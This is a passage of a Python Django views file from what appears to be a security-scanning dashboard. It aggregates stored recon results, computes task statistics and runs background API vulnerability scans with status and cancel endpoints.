        data['tech_stack'] = tech_payload.get('technologies') or tech_payload.get('tech_stack') or []

    whois = qs.filter(data_type='whois_query').first()
    if whois:
        data['whois'] = whois.payload or {}

    subdomain = qs.filter(data_type='subdomain_scan').first()
    if subdomain:
        items = (subdomain.payload or {}).get('subdomains') or []
        data['subdomains'] = {'count': len(items), 'items': items}

    ports = qs.filter(data_type='port_scan').first()
    if ports:
        ports_payload = ports.payload or {}
        ports_list = ports_payload.get('ports') or []
        formatted = []
        for p in ports_list:
            if isinstance(p, dict):
                if 'port' in p:
                    formatted.append({'port': p.get('port')})
            else:
                try:
                    formatted.append({'port': int(p)})
                except Exception:
                    continue
        data['ports'] = formatted

    return build_response(data=data)

@api_view(['GET'])
def dashboard_stats(request):
    vuln_types = ['vuln_scan', 'nuclei_scan', 'api_vuln']
    vuln_qs = CollectedData.objects.filter(data_type__in=vuln_types).order_by('-created_at')
    stats = {
        'vulnerabilities': vuln_qs.count(),
        'tasks': len(TASKS),
        'users': User.objects.count(),
        'analysis': CollectedData.objects.filter(status=CollectedData.STATUS_APPROVED).count(),
    }

    with TASKS_LOCK:
        task_values = list(TASKS.values())
    running = sum(1 for t in task_values if t.get('status') == 'running')
    completed = sum(1 for t in task_values if t.get('status') == 'completed')
    pending = sum(1 for t in task_values if t.get('status') in ['pending', 'queued'])
    total_tasks = running + completed + pending
    if total_tasks:
        running_percent = int(round(running / total_tasks * 100))
        completed_percent = int(round(completed / total_tasks * 100))
        pending_percent = max(0, 100 - running_percent - completed_percent)
    else:
        running_percent = completed_percent = pending_percent = 0

    task_progress = {
        'running': running,
        'completed': completed,
        'pending': pending,
        'runningPercent': running_percent,
        'completedPercent': completed_percent,
        'pendingPercent': pending_percent,
    }

    recent_vulns = [_extract_recent_vuln(item) for item in vuln_qs[:5]]

    return build_response(data={
        'stats': stats,
        'recentVulns': recent_vulns,
        'taskProgress': task_progress
    })

def _run_api_scan(task_id, target, auth_config, user_id, custom_endpoints=None):
    try:
        with TASKS_LOCK:
            if task_id not in TASKS:
                return
            task = TASKS[task_id]
            task['status'] = 'running'
            task['progress'] = 10
            task['message'] = 'Initializing scanner...'
        scanner = ApiScanner(target, auth_config, custom_endpoints=custom_endpoints)
        with TASKS_LOCK:
             TASKS[task_id]['message'] = "Validating authentication tokens..."
             
        auth_validation = scanner.validate_auth()
        endpoints = scanner.discover()
        
        with TASKS_LOCK:
            if TASKS.get(task_id, {}).get('status') == 'cancelled':
                return
            TASKS[task_id]['progress'] = 30
            TASKS[task_id]['message'] = f"Discovered {len(endpoints)} endpoints. Starting vulnerability scan..."
            TASKS[task_id]['endpoints'] = endpoints
        all_vulns = []
        total_endpoints = len(endpoints)
        
        if total_endpoints == 0:
             TASKS[task_id]['message'] = "No endpoints found to scan."
        else:
            for i, ep in enumerate(endpoints):
                if TASKS.get(task_id, {}).get('status') == 'cancelled':
                    return
                vulns = scanner.scan_endpoint(ep)
                if vulns:
                    all_vulns.extend(vulns)
                progress = 30 + int((i + 1) / total_endpoints * 60)
                with TASKS_LOCK:
                     TASKS[task_id]['progress'] = progress
                     TASKS[task_id]['message'] = f"Scanning {i+1}/{total_endpoints}: {ep}"

        with TASKS_LOCK:
            if TASKS.get(task_id, {}).get('status') == 'cancelled':
                return
            
            result_data = {
                'vulnerabilities': all_vulns,
                'endpoints': endpoints,
                'auth_validation': auth_validation,
                'stats': {
                    'total_endpoints': len(endpoints),
                    'vuln_count': len(all_vulns)
                }
            }
            
            TASKS[task_id]['result'] = result_data
            TASKS[task_id]['progress'] = 100
            TASKS[task_id]['status'] = 'completed'
            TASKS[task_id]['message'] = 'Scan completed successfully'
        try:
            user = None
            if user_id:
                try:
                    user = User.objects.get(id=user_id)
                except:
                    pass
            
            summary = f"API Scan on {target}: Found {len(all_vulns)} vulnerabilities across {len(endpoints)} endpoints"
            
            _persist_api_scan_result(target, result_data, auth_config, summary, user)
            
        except Exception as db_err:
            logger.error(f"Failed to persist API scan results: {db_err}")

    except Exception as e:
        logger.error(f"API Scan failed for task {task_id}: {e}")
        with TASKS_LOCK:
            if task_id in TASKS:
                TASKS[task_id]['status'] = 'failed'
                TASKS[task_id]['error'] = str(e)
                TASKS[task_id]['message'] = f"Error: {str(e)}"

def _persist_api_scan_result(target, result, auth_config, summary, user):
    safe_auth = {k: '***' for k in auth_config.keys()} if auth_config else {}
    
    CollectedData.objects.create(
            target=target,
            data_type='api_vuln',
            payload={
                'vulnerabilities': result['vulnerabilities'],
                'endpoints': result['endpoints'],
                'auth_config_summary': safe_auth,
                'auth_validation': result.get('auth_validation', {}),
                'stats': result['stats']
            },
            status='approved', 
            summary=summary,
            created_by=user
        )

@api_view(['POST'])
def api_scan_start(request):
    try:
        data = request.data
        target = data.get('target')
        auth_config = data.get('auth_config', {})
        custom_endpoints = data.get('endpoints', [])
        
        if not target:
            return build_response(code=400, message="Target URL is required")
            
        task_id = str(uuid.uuid4())
        
        with TASKS_LOCK:
            TASKS[task_id] = {
                'id': task_id,
                'type': 'api_scan',
                'target': target,
                'status': 'pending',
                'progress': 0,
                'created_at': time.time(),
                'cancel_event': threading.Event()
            }
        user_id = request.user.id if request.user.is_authenticated else None
        
        threading.Thread(
            target=_run_api_scan,
            args=(task_id, target, auth_config, user_id, custom_endpoints),
            daemon=True
        ).start()
        
        return build_response(data={'taskId': task_id})
        
    except Exception as e:
        return build_response(code=500, message=str(e))

@api_view(['GET'])
def api_scan_status(request, task_id):
    with TASKS_LOCK:
        task = TASKS.get(task_id)
        
    if not task:
        return build_response(code=404, message="Task not found")
        
    return build_response(data={
        'id': task['id'],
        'status': task['status'],
        'progress': task.get('progress', 0),
        'message': task.get('message', ''),
        'result': task.get('result'),
        'error': task.get('error')
    })

@api_view(['POST'])
def api_scan_cancel(request, task_id):
    with TASKS_LOCK:
        task = TASKS.get(task_id)
        if task:
            task['status'] = 'cancelled'
            task['message'] = 'Scan cancelled by user'
            
    return build_response(message="Cancellation requested")
